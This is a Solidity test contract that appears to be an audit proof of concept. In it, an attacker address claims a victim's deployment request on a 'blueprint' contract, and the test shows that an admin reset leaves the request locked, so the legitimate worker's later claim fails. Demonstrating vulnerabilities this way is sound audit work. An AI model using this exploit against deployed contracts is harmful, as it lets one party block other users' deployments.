// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);
    address constant LEGIT_WORKER = address(0xC0FFEE);

    function _createRequest(address user, bytes32 pid) internal returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function _claimData(bytes32 pid, bytes32 req) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pidA = bytes32(uint256(1));
        bytes32 reqA = _createRequest(VICTIM, pidA);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), _claimData(pidA, reqA));
        assertTrue(okBefore, "legit claim before should succeed");

        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqB = _createRequest(VICTIM, pidB);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Admin attempts recovery via resetAgentCreationStatus.
        blueprint.resetAgentCreationStatus(VICTIM, 1);

        // Verify reset did not clear the locked deployment request.
        (bool okStatus, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqB)
        );
        assertTrue(okStatus, "status query failed");
        (uint8 status, address deployWorker) = abi.decode(ret, (uint8, address));
        assertEq(uint256(status), 2, "status should remain Pickup");
        assertEq(deployWorker, ATTACKER, "worker should remain attacker");

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), _claimData(pidB, reqB));
        assertFalse(okAfter, "legit claim after should fail");
    }
}
